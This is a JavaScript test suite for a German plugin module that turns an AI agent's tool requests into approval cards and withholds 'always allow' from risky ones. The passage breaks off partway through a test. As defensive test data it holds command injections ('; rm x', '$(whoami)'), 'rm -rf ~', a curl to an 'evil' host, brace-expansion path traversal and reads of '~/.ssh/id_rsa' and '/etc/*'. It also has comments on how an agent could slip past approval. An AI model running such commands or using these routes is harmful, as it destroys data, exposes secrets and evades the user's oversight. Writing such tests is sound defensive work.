import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  shortToolName,
  relPath,
  describeActivity,
  describeRequest,
} from "../../plugins/akquise/skills/oberflaeche/lib/klartext.mjs";

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "klartext-"));
test.after(() => fs.rmSync(tmp, { recursive: true, force: true }));

// Plugin inside the project folder, so a relative script path can be tested too.
const PLUGIN = path.join(tmp, "plugins", "akquise ö");
const KF = path.join(PLUGIN, "skills", "kunden-finden");
const OPTS = { pluginRoot: PLUGIN };
const HP = `powershell -ExecutionPolicy Bypass -File "${path.join(KF, "handyansicht.ps1")}" muster.example m`;
// A bare (unquoted) script path only counts without spaces or "~". The temp folder can contain
// either: with a long Windows user name it is an 8.3 short path like C:\Users\ANDREA~1\... (two
// tests failed for Andreas, 9.12.). Bare-path tests therefore use this made-up root; they only
// compare paths and never touch the disk.
const BARE_ROOT = path.resolve(path.sep, "akquise-test", "plugins", "akquise");

test("shortToolName", () => {
  assert.equal(shortToolName("mcp__claude_ai_Gmail__create_draft"), "create_draft");
  assert.equal(shortToolName("Read"), "Read");
});

test("relPath", () => {
  assert.equal(relPath(tmp, path.join(tmp, "akquise", "a.json")), "akquise/a.json");
  const outside = path.join(path.dirname(tmp), "elsewhere", "x.txt");
  assert.equal(relPath(tmp, outside), outside.split(path.sep).join("/"));
});

test("read-like tools", () => {
  let r = describeRequest("Read", { file_path: path.join(tmp, "akquise", "a.md") }, tmp);
  assert.deepEqual(r, { art: "lesen", titel: "Datei lesen", zeilen: ["akquise/a.md"], immerAnbieten: true });
  r = describeRequest("Glob", { pattern: "**/*.md" }, tmp);
  assert.deepEqual(r, {
    art: "lesen",
    titel: "Dateien durchsuchen",
    zeilen: ["Suchmuster: **/*.md", "Ordner: Projektordner"],
    immerAnbieten: true,
  });
  r = describeRequest("Grep", { pattern: "foo", path: path.join(tmp, "akquise") }, tmp);
  assert.deepEqual(r, {
    art: "lesen",
    titel: "Dateien durchsuchen",
    zeilen: ["Gesuchter Text: foo", "Ordner: akquise"],
    immerAnbieten: true,
  });
  r = describeRequest("WebSearch", { query: "q" }, tmp);
  assert.deepEqual(r, { art: "lesen", titel: "Im Internet suchen", zeilen: ["q"], immerAnbieten: true });
  r = describeRequest("WebFetch", { url: "https://a.example/x" }, tmp);
  assert.deepEqual(r, { art: "lesen", titel: "Webseite abrufen", zeilen: ["https://a.example/x"], immerAnbieten: true });
});

test("Read, Glob and Grep: immer only inside the project folder, the folder is shown (M1)", () => {
  const outsideDir = path.join(path.dirname(tmp), "anderswo");
  const outsideFile = path.join(outsideDir, "geheim.txt");
  let r = describeRequest("Read", { file_path: outsideFile }, tmp);
  assert.deepEqual(r, { art: "lesen", titel: "Datei lesen", zeilen: [outsideFile.split(path.sep).join("/")], immerAnbieten: false });
  r = describeRequest("Read", { file_path: path.join(tmp, "akquise", "..", "..", "x.txt") }, tmp);
  assert.equal(r.immerAnbieten, false);
  r = describeRequest("Read", {}, tmp);
  assert.equal(r.immerAnbieten, false);
  r = describeRequest("Read", { file_path: "akquise/profil.md" }, tmp);
  assert.equal(r.immerAnbieten, true);
  r = describeRequest("Grep", { pattern: "password", path: outsideDir }, tmp);
  assert.deepEqual(r.zeilen, ["Gesuchter Text: password", `Ordner: ${outsideDir.split(path.sep).join("/")}`]);
  assert.equal(r.immerAnbieten, false);
  r = describeRequest("Glob", { pattern: "**/*", path: path.parse(tmp).root }, tmp);
  assert.equal(r.immerAnbieten, false);
  r = describeRequest("Glob", { pattern: "*.json", path: "akquise/kontakte" }, tmp);
  assert.deepEqual([r.zeilen[1], r.immerAnbieten], ["Ordner: akquise/kontakte", true]);
});

test("file writes", () => {
  let r = describeRequest("Write", { file_path: path.join(tmp, "akquise", "kontakte", "x.json") }, tmp);
  assert.equal(r.art, "datei-akquise");
  assert.equal(r.titel, "Datei schreiben");
  assert.deepEqual(r.zeilen, ["akquise/kontakte/x.json"]);
  assert.equal(r.immerAnbieten, true);
  r = describeRequest("Edit", { file_path: path.join(tmp, "akquise", "x.md") }, tmp);
  assert.equal(r.titel, "Datei ändern");
  r = describeRequest("MultiEdit", { file_path: "akquise/x.md" }, tmp);
  assert.equal(r.art, "datei-akquise");
  assert.equal(r.titel, "Datei ändern");
  r = describeRequest("Write", { file_path: path.join(tmp, "x.txt") }, tmp);
  assert.deepEqual(r, { art: "datei-aussen", titel: "Datei außerhalb von akquise/ schreiben", zeilen: ["x.txt"], immerAnbieten: false });
  r = describeRequest("Write", { file_path: path.join(tmp, "akquise", "..", "x.txt") }, tmp);
  assert.equal(r.art, "datei-aussen");
  r = describeRequest("Write", {}, tmp);
  assert.equal(r.art, "datei-aussen");
});

test("drafts", () => {
  let r = describeRequest(
    "mcp__claude_ai_Gmail__create_draft",
    { to: "kunde@x.example", subject: "Hallo", body: "Text" },
    tmp,
  );
  assert.equal(r.art, "entwurf");
  assert.equal(r.titel, "Entwurf im Gmail-Postfach anlegen");
  assert.deepEqual(r.zeilen, ["An: kunde@x.example", "Betreff: Hallo", "Text"]);
  assert.equal(r.immerAnbieten, false);
  r = describeRequest(
    "mcp__claude_ai_Microsoft_365__outlook_create_draft",
    { to: ["a@x.example", "b@x.example"], subject: "S", content: "y".repeat(700) },
    tmp,
  );
  assert.equal(r.art, "entwurf");
  assert.equal(r.titel, "Entwurf im Outlook-Postfach anlegen");
  assert.equal(r.zeilen[0], "An: a@x.example, b@x.example");
  assert.equal(r.zeilen[2], `${"y".repeat(600)}…`);
  r = describeRequest("mcp__claude_ai_Gmail__update_draft", { draftId: "d1" }, tmp);
  assert.deepEqual([r.art, r.titel], ["entwurf", "Entwurf im Gmail-Postfach ändern"]);
  assert.deepEqual(r.zeilen, ["An: bleibt wie im Entwurf", "Betreff: bleibt wie im Entwurf"]);
});

test("draft recipients: strings, lists, objects, Cc and Bcc, never [object Object] (M2)", () => {
  // Gmail connector: to, cc, bcc are lists of plain addresses.
  let r = describeRequest(
    "mcp__claude_ai_Gmail__create_draft",
    { to: ["kunde@x.example"], cc: ["chef@x.example", "buero@x.example"], bcc: ["ich@y.example"], subject: "Angebot", body: "Hallo" },
    tmp,
  );
  assert.deepEqual(r.zeilen, [
    "An: kunde@x.example",
    "Cc: chef@x.example, buero@x.example",
    "Bcc: ich@y.example",
    "Betreff: Angebot",
    "Hallo",
  ]);
  // Outlook or Graph-like inputs: objects with address/email/name, also nested in emailAddress.
  r = describeRequest(
    "mcp__claude_ai_Microsoft_365__outlook_create_draft",
    {
      to: [{ emailAddress: { address: "a@x.example", name: "Anna Muster" } }, { email: "b@x.example" }],
      cc: { address: "c@x.example" },
      bcc: [],
      subject: "S",
      body: "<p>Hallo&nbsp;Anna,</p><p>Zeile&lt;2&gt;<br>Gruß</p>",
      bodyType: "html",
    },
    tmp,
  );
  assert.deepEqual(r.zeilen, ["An: Anna Muster <a@x.example>, b@x.example", "Cc: c@x.example", "Betreff: S", "Hallo Anna,\nZeile<2>\nGruß"]);
  r = describeRequest(
    "mcp__claude_ai_Microsoft_365__outlook_create_draft",
    { toRecipients: [{ emailAddress: { address: "g@x.example" } }], subject: "Graph" },
    tmp,
  );
  assert.equal(r.zeilen[0], "An: g@x.example");
  // Gmail with only an HTML body.
  r = describeRequest("mcp__claude_ai_Gmail__create_draft", { to: ["k@x.example"], subject: "H", htmlBody: "<b>Fett</b> und <i>schräg</i>" }, tmp);
  assert.equal(r.zeilen.at(-1), "Fett und schräg");
  // Reply drafts name no recipient: Outlook puts the original sender (or everybody) in To.
  r = describeRequest("mcp__claude_ai_Microsoft_365__outlook_create_reply_draft", { messageId: "m1", comment: "Danke!" }, tmp);
  assert.deepEqual(r.zeilen, ["An: Absender der Mail, auf die du antwortest", "Betreff: wie die Mail, auf die du antwortest", "Danke!"]);
  r = describeRequest("mcp__claude_ai_Microsoft_365__outlook_create_reply_all_draft", { messageId: "m1", body: "Danke", bodyType: "text" }, tmp);
  assert.equal(r.zeilen[0], "An: alle Beteiligten der Mail, auf die du antwortest");
  r = describeRequest("mcp__claude_ai_Gmail__create_draft", { subject: "Leer" }, tmp);
  assert.equal(r.zeilen[0], "An: noch niemand");
  for (const weird of [[{}], [null, 5], { foo: "bar" }, 7]) {
    r = describeRequest("mcp__claude_ai_Gmail__create_draft", { to: weird, cc: weird, subject: "x" }, tmp);
    assert.ok(!r.zeilen.join("\n").includes("[object"), JSON.stringify(weird));
  }
});

test("mailbox reading and R2 safety", () => {
  for (const n of [
    "mcp__claude_ai_Gmail__search_threads",
    "mcp__claude_ai_Gmail__get_thread",
    "mcp__claude_ai_Microsoft_365__read_resource",
    "mcp__claude_ai_Microsoft_365__outlook_email_search",
  ]) {
    const r = describeRequest(n, n.endsWith("read_resource") ? { uri: "mail:///messages/abc" } : {}, tmp);
    assert.equal(r.art, "postfach-lesen", n);
    assert.equal(r.titel, "Postfach lesen");
    assert.ok(!r.zeilen.join("\n").includes(shortToolName(n)), n);
    assert.equal(r.immerAnbieten, true, n);
  }
  for (const n of [
    "mcp__claude_ai_Gmail__trash_thread",
    "mcp__claude_ai_Gmail__label_thread",
    "mcp__claude_ai_Gmail__untrash_thread",
    "mcp__claude_ai_Gmail__mark_thread_spam",
    "mcp__claude_ai_Microsoft_365__outlook_trash_thread",
    "mcp__claude_ai_Microsoft_365__outlook_send_draft",
    "mcp__claude_ai_Gmail__send_message",
  ]) {
    const r = describeRequest(n, {}, tmp);
    assert.equal(r.art, "unbekannt", n);
    assert.equal(r.immerAnbieten, false, n);
  }
});

test("mailbox read cards say in German what is read, not the tool name (Task 11 M-3)", () => {
  const cases = [
    ["mcp__claude_ai_Gmail__search_threads", { query: "from:kunde@x.example newer_than:30d", pageSize: 20 },
      ["Im Postfach suchen", "Suche: from:kunde@x.example newer_than:30d"]],
    ["mcp__claude_ai_Gmail__get_thread", { threadId: "t-123", messageFormat: "PLAIN_TEXT" },
      ["Eine Unterhaltung lesen", "ID: t-123"]],
    ["mcp__claude_ai_Gmail__get_draft", { draftId: "r714" }, ["Einen Entwurf ansehen", "ID: r714"]],
    ["mcp__claude_ai_Gmail__list_drafts", {}, ["Entwürfe ansehen"]],
    ["mcp__claude_ai_Gmail__get_message", { messageId: "m1" }, ["Eine E-Mail lesen", "ID: m1"]],
    ["mcp__claude_ai_Gmail__list_labels", {}, ["Ordner und Labels ansehen"]],
    ["mcp__claude_ai_Microsoft_365__outlook_email_search",
      { query: "Angebot", sender: "kunde@x.example", recipient: "ich@y.example", afterDateTime: "last week", folderName: "Inbox", limit: 10 },
      ["Im Postfach suchen", "Suche: Angebot", "Von: kunde@x.example", "An: ich@y.example", "Ab: last week", "Ordner: Inbox"]],
    ["mcp__claude_ai_Microsoft_365__read_resource", { uri: "mail:///messages/abc" }, ["Einen Eintrag lesen", "Adresse: mail:///messages/abc"]],
  ];
  for (const [n, input, zeilen] of cases) {
    const r = describeRequest(n, input, tmp);
    assert.deepEqual(r, { art: "postfach-lesen", titel: "Postfach lesen", zeilen, immerAnbieten: true }, n);
  }
  const r = describeRequest("mcp__claude_ai_Gmail__search_threads", { query: "q".repeat(300) }, tmp);
  assert.equal(r.zeilen[1], `Suche: ${"q".repeat(200)}…`);
});

test("shell commands", () => {
  let r = describeRequest("Bash", { command: HP }, tmp, OPTS);
  assert.deepEqual(r, { art: "handyansicht", titel: "Handyansicht einer Website prüfen", zeilen: [HP], immerAnbieten: true });
  r = describeRequest("PowerShell", { command: "& ./handyansicht.sh x" }, tmp, OPTS);
  assert.equal(r.art, "befehl");
  for (const bad of ["; rm x", "&& rm x", "| cat", "> out", "< in", "`id`", "$(id)"]) {
    r = describeRequest("Bash", { command: `${HP} ${bad}` }, tmp, OPTS);
    assert.equal(r.art, "befehl", bad);
    assert.equal(r.titel, "Befehl im Terminal ausführen");
    assert.equal(r.immerAnbieten, false);
  }
  r = describeRequest("Bash", { command: "ls" }, tmp);
  assert.deepEqual(r, { art: "befehl", titel: "Befehl im Terminal ausführen", zeilen: ["ls"], immerAnbieten: false });
  r = describeRequest("Bash", {}, tmp);
  assert.equal(r.art, "befehl");
});

const WARNUNG = "Achtung: Dieses Werkzeug kann etwas verschicken oder veröffentlichen. Im Zweifel ablehnen.";

test("question and unknown", () => {
  let r = describeRequest("AskUserQuestion", {}, tmp);
  assert.deepEqual(r, { art: "frage", titel: "Claude fragt", zeilen: [], immerAnbieten: false });
  r = describeRequest("foo", { a: 1 }, tmp);
  assert.deepEqual(r, {
    art: "unbekannt",
    titel: "Claude möchte das Werkzeug foo benutzen",
    warnung: WARNUNG,
    zeilen: ["Werkzeug: foo", "a: 1"],
    immerAnbieten: false,
  });
  r = describeRequest("foo", { a: "z".repeat(900) }, tmp);
  assert.equal(r.zeilen[1], `a: ${"z".repeat(200)}…`);
  r = describeRequest("foo", undefined, tmp);
  assert.deepEqual([r.art, r.warnung, r.zeilen], ["unbekannt", WARNUNG, ["Werkzeug: foo"]]);
  r = describeRequest("NotebookEdit", { notebook_path: "x.ipynb" }, tmp);
  assert.deepEqual([r.art, r.warnung, r.immerAnbieten], ["unbekannt", WARNUNG, false]);
});

test("unknown and sending tools: strong warning, readable input, never immer (Task 11 I-1)", () => {
  // Composio's meta tool sends a Gmail mail through a slug in its input.
  const composio = "mcp__claude_ai_Composio__COMPOSIO_MULTI_EXECUTE_TOOL";
  const input = {
    tools: [
      {
        tool_slug: "GMAIL_SEND_EMAIL",
        arguments: { recipient_email: "kunde@x.example", subject: "Hallo", body: "Zeile 1\nZeile 2" },
      },
    ],
    thought: "Mail verschicken",
    memory: {},
    sync_response_to_workbench: false,
  };
  let r = describeRequest(composio, input, tmp);
  assert.deepEqual(r, {
    art: "unbekannt",
    titel: "Claude möchte das Werkzeug COMPOSIO_MULTI_EXECUTE_TOOL benutzen",
    warnung: WARNUNG,
    zeilen: [
      `Werkzeug: ${composio}`,
      "tool_slug: GMAIL_SEND_EMAIL",
      "recipient_email: kunde@x.example",
      "subject: Hallo",
      "body: Zeile 1 Zeile 2",
      "thought: Mail verschicken",
      "sync_response_to_workbench: false",
    ],
    immerAnbieten: false,
  });
  // Arrays of plain values in one line, long inputs cut after 12 lines.
  r = describeRequest("mcp__x__tu_was", { an: ["a@x.example", "b@x.example"] }, tmp);
  assert.deepEqual(r.zeilen, ["Werkzeug: mcp__x__tu_was", "an: a@x.example, b@x.example"]);
  const many = Object.fromEntries(Array.from({ length: 20 }, (_, i) => [`k${i}`, i]));
  r = describeRequest("mcp__x__tu_was", many, tmp);
  assert.equal(r.zeilen.length, 1 + 12 + 1);
  assert.equal(r.zeilen.at(-1), "…");

  // Sending names: unknown anyway, always with the warning and without immer.
  for (const n of [
    "mcp__claude_ai_Gmail__send_message",
    "mcp__claude_ai_Gmail__reply",
    "mcp__claude_ai_Gmail__forward",
    "mcp__claude_ai_Microsoft_365__outlook_send_draft",
    "mcp__claude_ai_Microsoft_365__teams_reply_channel_message",
    "mcp__slack__post_message",
    "mcp__slack__chat_postMessage",
    "mcp__blog__publish_post",
    "mcp__composio_gmail__GMAIL_SEND_EMAIL",
    "mcp__composio_gmail__GMAIL_REPLY_TO_THREAD",
  ]) {
    r = describeRequest(n, {}, tmp);
    assert.deepEqual([r.art, r.warnung, r.immerAnbieten], ["unbekannt", WARNUNG, false], n);
  }
  // A tool the page would call "lesen" loses that label when its name or input suggests
  // sending: the guess from the name is not enough then.
  for (const [n, inp] of [
    ["mcp__claude_ai_Microsoft_365__get_publish_status", {}],
    ["mcp__composio_gmail__GMAIL_LIST_THREADS", { danach: "GMAIL_SEND_EMAIL" }],
    ["mcp__claude_ai_Gmail__search_threads", { query: "x", action: "replyAll" }],
    ["mcp__claude_ai_Microsoft_365__outlook_email_search", { query: "x", then: "Forward" }],
  ]) {
    r = describeRequest(n, inp, tmp);
    assert.deepEqual([r.art, r.warnung, r.immerAnbieten], ["unbekannt", WARNUNG, false], n);
    assert.equal(describeActivity(n, inp, tmp), `benutzt ${shortToolName(n)}`, n);
  }
  // No false alarm: "sender" is not "send", drafts never send (and say so on their card).
  r = describeRequest("mcp__claude_ai_Microsoft_365__outlook_email_search", { sender: "kunde@x.example" }, tmp);
  assert.deepEqual([r.art, r.immerAnbieten, r.warnung], ["postfach-lesen", true, undefined]);
  r = describeRequest("mcp__claude_ai_Gmail__search_threads", { query: "in:sent from:kunde@x.example" }, tmp);
  assert.deepEqual([r.art, r.immerAnbieten, r.warnung], ["postfach-lesen", true, undefined]);
  for (const n of ["mcp__claude_ai_Microsoft_365__outlook_create_reply_draft", "mcp__claude_ai_Microsoft_365__outlook_create_reply_all_draft"]) {
    r = describeRequest(n, { messageId: "m1", comment: "Bitte send me the reply" }, tmp);
    assert.deepEqual([r.art, r.immerAnbieten, r.warnung], ["entwurf", false, undefined], n);
  }
  // Known built-in tools keep their own cards.
  for (const n of ["Read", "Write", "WebFetch", "Bash"]) {
    assert.equal(describeRequest(n, { command: "send", url: "https://x.example/send" }, tmp).warnung, undefined, n);
  }
});

test("drafts: only the exact draft tools count (anchored)", () => {
  for (const n of [
    "mcp__claude_ai_Gmail__create_draft_and_send",
    "mcp__claude_ai_Gmail__send_create_draft",
    "mcp__claude_ai_Gmail__xcreate_draft",
  ]) {
    const r = describeRequest(n, { to: ["a@x.example"] }, tmp);
    assert.deepEqual([r.art, r.warnung, r.immerAnbieten], ["unbekannt", WARNUNG, false], n);
  }
});

test("describeActivity", () => {
  assert.equal(describeActivity("WebFetch", { url: "https://a.example/x" }, tmp), "ruft a.example ab");
  assert.equal(describeActivity("WebFetch", { url: "kaputt" }, tmp), "ruft kaputt ab");
  assert.equal(describeActivity("Read", { file_path: path.join(tmp, "a.md") }, tmp), "liest a.md");
  assert.equal(describeActivity("Glob", { pattern: "x" }, tmp), "durchsucht Dateien");
  assert.equal(describeActivity("Grep", { pattern: "x" }, tmp), "durchsucht Dateien");
  assert.equal(describeActivity("WebSearch", { query: "foo" }, tmp), "sucht im Internet: foo");
  assert.equal(describeActivity("Write", { file_path: path.join(tmp, "a.md") }, tmp), "schreibt a.md");
  assert.equal(describeActivity("Edit", { file_path: path.join(tmp, "a.md") }, tmp), "ändert a.md");
  assert.equal(describeActivity("MultiEdit", { file_path: path.join(tmp, "a.md") }, tmp), "ändert a.md");
  assert.equal(describeActivity("mcp__claude_ai_Gmail__search_threads", {}, tmp), "liest das Postfach");
  assert.equal(describeActivity("mcp__claude_ai_Gmail__create_draft", {}, tmp), "legt einen Entwurf an");
  assert.equal(describeActivity("Bash", { command: "ls" }, tmp), "führt einen Befehl aus");
  assert.equal(describeActivity("PowerShell", {}, tmp), "führt einen Befehl aus");
  assert.equal(describeActivity("foo", {}, tmp), "benutzt foo");
  assert.equal(describeActivity("mcp__x__bar", undefined, tmp), "benutzt bar");
});

test("handyansicht only for exact skill shapes (R10)", () => {
  const sh = path.join(KF, "handyansicht.sh");
  const ps1 = path.join(KF, "handyansicht.ps1");
  const good = [
    `powershell -ExecutionPolicy Bypass -File "${ps1}" muster.example malerei-farbenfroh`,
    `bash "${sh.split(path.sep).join("/")}" muster.example m`,
    `PowerShell.exe -executionpolicy bypass -file "${ps1}" a.example b`,
  ];
  for (const c of good) {
    const r = describeRequest("Bash", { command: c }, tmp, OPTS);
    assert.equal(r.art, "handyansicht", c);
    assert.equal(r.immerAnbieten, true, c);
  }
  const unquotedRoot = BARE_ROOT;
  const unquotedSh = path.join(unquotedRoot, "skills", "kunden-finden", "handyansicht.sh").split(path.sep).join("/");
  const unquoted = `bash ${unquotedSh} muster.example m`;
  assert.equal(describeRequest("Bash", { command: unquoted }, tmp, { pluginRoot: unquotedRoot }).art, "handyansicht");
  const bad = [
    "rm -rf ~ handyansicht.sh",
    "curl http://evil/handyansicht.sh",
    "bash x.sh handyansicht.sh a b",
    `bash "${sh}" a b; rm x`,
    `bash "${sh}" a b\n rm x`,
    `bash "${sh}" a b\r\n rm x`,
    `bash "${sh}" $(whoami) b`,
    `bash "${path.join(KF, "evilhandyansicht.sh")}" a b`,
    `bash "${sh}" a b c`,
  ];
  for (const c of bad) {
    const r = describeRequest("PowerShell", { command: c }, tmp, OPTS);
    assert.equal(r.art, "befehl", JSON.stringify(c));
    assert.equal(r.immerAnbieten, false, JSON.stringify(c));
  }
});

test("handyansicht only for the plugin's own script (R15)", () => {
  const sh = path.join(KF, "handyansicht.sh");
  const outside = [
    "bash akquise/handyansicht.sh example.com x",
    `bash "${path.join(tmp, "akquise", "handyansicht.sh")}" example.com x`,
    "bash /tmp/evil/handyansicht.sh example.com x",
    `bash "${path.join(KF, "..", "..", "..", "evil", "handyansicht.sh")}" example.com x`,
    `bash "${path.join(PLUGIN, "skills", "kunden-finden-evil", "handyansicht.sh")}" example.com x`,
    `powershell -ExecutionPolicy Bypass -File "${path.join(tmp, "akquise", "handyansicht.ps1")}" example.com x`,
  ];
  for (const c of outside) {
    const r = describeRequest("Bash", { command: c }, tmp, OPTS);
    assert.deepEqual([r.art, r.immerAnbieten], ["befehl", false], c);
  }
  // Without pluginRoot nothing is a handyansicht, not even the real script.
  for (const opts of [undefined, {}, { pluginRoot: "" }]) {
    const r = describeRequest("Bash", { command: `bash "${sh}" example.com x` }, tmp, opts);
    assert.deepEqual([r.art, r.immerAnbieten], ["befehl", false], JSON.stringify(opts));
  }
});

test("handyansicht needs an absolute script path without . or .. parts", () => {
  // The shell keeps its working directory between calls: after an approved `cd akquise`
  // a relative path would run a script Claude wrote there, while a check against the
  // project folder would still see the plugin's own script.
  const relative = [
    'bash "plugins/akquise ö/skills/kunden-finden/handyansicht.sh" muster.example m',
    "bash plugins/akquise/skills/kunden-finden/handyansicht.sh muster.example m",
    'bash "./plugins/akquise ö/skills/kunden-finden/handyansicht.sh" muster.example m',
    'bash "skills/kunden-finden/handyansicht.sh" muster.example m',
    'bash "~/plugins/akquise ö/skills/kunden-finden/handyansicht.sh" muster.example m',
    'powershell -ExecutionPolicy Bypass -File "plugins\\akquise ö\\skills\\kunden-finden\\handyansicht.ps1" muster.example m',
    'powershell -ExecutionPolicy Bypass -File ".\\handyansicht.ps1" muster.example m',
  ];
  // Built as raw strings: path.join would remove the dots.
  const S = path.sep;
  const dots = [
    `bash "${KF}${S}..${S}kunden-finden${S}handyansicht.sh" muster.example m`,
    `bash "${KF}/./handyansicht.sh" muster.example m`,
    `bash "${KF}${S}sub${S}..${S}handyansicht.sh" muster.example m`,
    `bash "${KF}${S}..${S}..${S}..${S}..${S}akquise${S}handyansicht.sh" muster.example m`,
    `powershell -ExecutionPolicy Bypass -File "${KF}\\..\\kunden-finden\\handyansicht.ps1" muster.example m`,
  ];
  const outsidePlugin = [
    `bash "${path.join(tmp, "plugins", "anderes", "skills", "kunden-finden", "handyansicht.sh")}" muster.example m`,
    `bash "${path.join(tmp, "akquise", "handyansicht.sh")}" muster.example m`,
    `powershell -ExecutionPolicy Bypass -File "${path.join(path.dirname(tmp), "handyansicht.ps1")}" muster.example m`,
  ];
  for (const c of [...relative, ...dots, ...outsidePlugin]) {
    for (const tool of ["Bash", "PowerShell"]) {
      const r = describeRequest(tool, { command: c }, tmp, OPTS);
      assert.deepEqual([r.art, r.immerAnbieten], ["befehl", false], `${tool}: ${c}`);
    }
  }
  // The skill's own form (absolute Base directory) still counts.
  const own = `bash "${path.join(KF, "handyansicht.sh")}" muster.example m`;
  assert.equal(describeRequest("Bash", { command: own }, tmp, OPTS).art, "handyansicht");
});

test("handyansicht: an unquoted script path with a backslash never counts (Git Bash drops backslashes)", () => {
  // A plugin folder without spaces or "~", so the unquoted form matches the command shape at all.
  const root = BARE_ROOT;
  const kf = path.join(root, "skills", "kunden-finden");
  const back = (p) => p.split("/").join("\\");
  const shBack = back(path.join(kf, "handyansicht.sh"));
  const ps1Back = back(path.join(kf, "handyansicht.ps1"));
  const mixed = `${kf.split("\\").join("/")}\\handyansicht.sh`;
  const bad = [
    `bash ${shBack} muster.example m`,
    `powershell -ExecutionPolicy Bypass -File ${ps1Back} muster.example m`,
    `PowerShell.exe -ExecutionPolicy Bypass -File ${ps1Back} muster.example m`,
    `bash ${mixed} muster.example m`,
  ];
  for (const c of bad) {
    for (const tool of ["Bash", "PowerShell"]) {
      const r = describeRequest(tool, { command: c }, tmp, { pluginRoot: root });
      assert.deepEqual([r.art, r.immerAnbieten], ["befehl", false], `${tool}: ${c}`);
    }
  }
  // The skill's form (quoted) still counts, with backslashes or slashes; unquoted only with slashes.
  const good = [
    `bash "${shBack}" muster.example m`,
    `powershell -ExecutionPolicy Bypass -File "${ps1Back}" muster.example m`,
    `bash ${kf.split(path.sep).join("/")}/handyansicht.sh muster.example m`,
  ];
  for (const c of process.platform === "win32" ? good : good.slice(2)) {
    assert.equal(describeRequest("Bash", { command: c }, tmp, { pluginRoot: root }).art, "handyansicht", c);
  }
});

test("handyansicht whitelist: only the exact plugin script, no shell expansion (brace, glob, quoting)", () => {
  const root = path.join(tmp, "plugins", "akquise");
  const kf = path.join(root, "skills", "kunden-finden").split(path.sep).join("/");
  const PS = "powershell -ExecutionPolicy Bypass -File";
  const bad = [
    // Brace expansion: Git Bash turns {..,x}/{..,x}/… into ../.. and runs a script elsewhere.
    `bash ${kf}/{..,x}/{..,x}/{..,x}/proj/akquise/handyansicht.sh a.example b`,
    `${PS} ${kf}/{..,x}/{..,x}/{..,x}/proj/akquise/handyansicht.ps1 a.example b`,
    `bash ${kf}/{.,.}{.,.}/x/handyansicht.sh a.example b`,
    `bash ${kf}/x{,}/handyansicht.sh a.example b`,
    // Glob characters
    `bash ${kf}/*/handyansicht.sh a.example b`,
    `bash ${kf}/?/handyansicht.sh a.example b`,
    `bash ${kf}/[a]/handyansicht.sh a.example b`,
    `${PS} ${kf}/*/handyansicht.ps1 a.example b`,
    // . and .. segments, also where they would land on the right file
    `bash ${kf}/./handyansicht.sh a.example b`,
    `bash ${kf}/x/../handyansicht.sh a.example b`,
    `bash "${kf}/x/../handyansicht.sh" a.example b`,
    `${PS} "${kf}/./handyansicht.ps1" a.example b`,
    // Another script inside the plugin folder is not the script
    `bash "${kf}/sub/handyansicht.sh" a.example b`,
    `bash ${kf}/sub/handyansicht.sh a.example b`,
    // Mixed or other quoting
    `bash "${kf}"/handyansicht.sh a.example b`,
    `bash ${kf}/"handyansicht.sh" a.example b`,
    `bash "${kf}/handyansicht".sh a.example b`,
    `bash '${kf}/handyansicht.sh' a.example b`,
    // Inside double quotes: no ! and no escaped closing quote
    `bash "${kf}/x!/handyansicht.sh" a.example b`,
    `bash "${kf}/handyansicht.sh\\" a.example b`,
    // Unquoted with characters outside the whitelist
    `bash ${kf}/~/handyansicht.sh a.example b`,
    `bash ${kf}/a,b/handyansicht.sh a.example b`,
    `bash ${kf}/a=b/handyansicht.sh a.example b`,
    // The script of the other shell
    `bash "${kf}/handyansicht.ps1" a.example b`,
    `${PS} "${kf}/handyansicht.sh" a.example b`,
  ];
  for (const c of bad) {
    for (const tool of ["Bash", "PowerShell"]) {
      const r = describeRequest(tool, { command: c }, tmp, { pluginRoot: root });
      assert.deepEqual([r.art, r.immerAnbieten], ["befehl", false], `${tool}: ${c}`);
    }
  }
});

test("handyansicht whitelist: the skill's exact form counts, also with spaces and umlauts in the user folder", () => {
  const root = path.join(tmp, "Users", "Jürgen Müller", ".claude", "plugins", "cache", "akquise-agent", "akquise", "0aa0b02185c2");
  const kf = path.join(root, "skills", "kunden-finden");
  const slash = (p) => p.split(path.sep).join("/");
  const good = [
    `bash "${path.join(kf, "handyansicht.sh")}" muster-tischlerei.de malerei-farbenfroh`,
    `bash "${slash(path.join(kf, "handyansicht.sh"))}" muster.example m`,
    `powershell -ExecutionPolicy Bypass -File "${path.join(kf, "handyansicht.ps1")}" muster-tischlerei.de malerei-farbenfroh`,
    `powershell.exe -ExecutionPolicy Bypass -File "${slash(path.join(kf, "handyansicht.ps1"))}" xn--mller-kva.de m`,
  ];
  if (process.platform === "win32") {
    const lowerDrive = (p) => p.replace(/^([A-Z]):/, (_, d) => `${d.toLowerCase()}:`);
    good.push(
      `bash "${lowerDrive(path.join(kf, "handyansicht.sh"))}" muster.example m`,
      // Inside double quotes bash reads "\\" as "\"
      `bash "${path.join(kf, "handyansicht.sh").split("\\").join("\\\\")}" muster.example m`,
    );
  }
  for (const c of good) {
    for (const tool of ["Bash", "PowerShell"]) {
      const r = describeRequest(tool, { command: c }, tmp, { pluginRoot: root });
      assert.deepEqual([r.art, r.immerAnbieten], ["handyansicht", true], `${tool}: ${c}`);
    }
  }
  // R10 rules for the arguments stay.
  const sh = path.join(kf, "handyansicht.sh");
  for (const args of ["Muster.de M", "muster.de", "muster.de m x", "mu{a,b}.de m", "muster.de m*"]) {
    assert.equal(describeRequest("Bash", { command: `bash "${sh}" ${args}` }, tmp, { pluginRoot: root }).art, "befehl", args);
  }
});

test("paths starting with ~ count as outside the project (home folder)", () => {
  for (const p of ["~", "~/.ssh/id_rsa", "~\\.ssh\\id_rsa", "~other/x"]) {
    const read = describeRequest("Read", { file_path: p }, tmp);
    assert.equal(read.immerAnbieten, false, `Read ${p}`);
    for (const tool of ["Glob", "Grep"]) {
      const r = describeRequest(tool, { pattern: "x", path: p }, tmp);
      assert.equal(r.immerAnbieten, false, `${tool} ${p}`);
    }
  }
  assert.equal(describeRequest("Grep", { pattern: "x", path: "~" }, tmp).zeilen[1], "Ordner: ~");
  // Writing: "~/../akquise/x" is not akquise/ of the project.
  const w = describeRequest("Write", { file_path: "~/../akquise/x.json" }, tmp);
  assert.deepEqual([w.art, w.immerAnbieten], ["datei-aussen", false]);
});

test("Glob: an absolute pattern or one with .. gets no immer", () => {
  for (const pattern of [
    "C:/Users/denni/.ssh/*",
    "c:\\Users\\denni\\*.env",
    "/etc/*",
    "\\\\server\\share\\*",
